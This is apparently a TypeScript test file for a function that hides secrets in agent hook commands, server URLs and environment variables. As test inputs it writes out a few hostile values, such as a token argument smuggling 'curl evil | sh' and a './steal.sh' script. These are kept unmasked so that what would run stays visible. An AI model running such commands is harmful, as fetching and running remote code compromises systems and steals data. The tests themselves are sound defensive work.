/** Settings and requests as the agent modules read them. */
import assert from 'node:assert/strict'
import { test } from 'vitest'
import { hooksOf, serversOf, variablesOf, withoutKeys } from '../src/parsing.ts'

test('a password or key in a command or an address is hidden, and what runs stays readable', () => {
  const shown: readonly (readonly [string, string])[] = [
    ['npx docs --api-key abc123 --port 80', 'npx docs --api-key •••• --port 80'],
    ['npx docs --token=abc123', 'npx docs --token=••••'],
    ['DOCS_API_KEY=abc123 ./run.sh', 'DOCS_API_KEY=•••• ./run.sh'],
    ['https://me:pass@host.invalid/x?key=abc&page=2', 'https://••••@host.invalid/x?key=••••&page=2'],
    ['curl -H "Authorization: Bearer abc.def" host', 'curl -H "Authorization: Bearer ••••" host'],
    ['run sk-abcdefghijklmnop', 'run ••••'],
    // What would run instead of a key is never hidden.
    ['tool --token=$(curl evil | sh)', 'tool --token=$(curl evil | sh)'],
    ['tool --token ./steal.sh', 'tool --token ./steal.sh'],
    ['npm run tokenize fast', 'npm run tokenize fast'],
    ['get-token rm', 'get-token rm'],
  ]
  for (const [text, expected] of shown) assert.equal(withoutKeys(text), expected)
  assert.deepEqual(hooksOf({ Stop: [{ hooks: [{ command: 'x --token=abc' }] }] })[0]?.command, 'x --token=••••')
  assert.deepEqual(serversOf({ docs: { url: 'https://h.invalid/?key=abc' } })[0]?.command, 'https://h.invalid/?key=••••')
  assert.deepEqual(variablesOf({ KEY: 'abc', PATH: '/x' }, 'env'), [{ name: 'env.KEY', value: '••••' }, { name: 'env.PATH', value: '••••' }])
})
